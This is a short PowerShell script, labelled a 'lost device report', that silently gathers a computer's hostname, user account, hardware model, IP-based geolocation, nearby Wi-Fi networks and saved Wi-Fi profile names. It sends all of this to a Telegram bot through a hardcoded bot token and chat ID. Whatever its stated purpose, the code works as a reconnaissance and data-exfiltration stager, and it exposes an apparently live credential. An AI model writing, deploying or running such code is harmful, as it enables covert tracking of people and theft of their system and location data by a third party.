$geo  = try { Invoke-RestMethod https://ipinfo.io/json -TimeoutSec 8 } catch {}
$wifi = ((netsh wlan show networks mode=bssid) -join "`n")
$prof = ((netsh wlan show profiles) -join "`n")
$cs   = Get-CimInstance Win32_ComputerSystem

$msg = @"
LOST DEVICE REPORT
HOST : $env:COMPUTERNAME
USER : $env:USERDOMAIN\$env:USERNAME
MODEL: $($cs.Manufacturer) $($cs.Model)
IP   : $($geo.ip) | $($geo.city), $($geo.region), $($geo.country) | $($geo.org)
LOC  : $($geo.loc)
NETWORKS:
$wifi
SAVED PROFILES:
$prof
"@
Invoke-RestMethod "https://api.telegram.org/bot9081346144:AAGE3GNfjNRk6pJ6qSr6ACASG3r67_Dsz6I/sendMessage" `
  -Body @{ chat_id="7426412434"; text=$msg.Substring(0,[Math]::Min(3800,$msg.Length)) }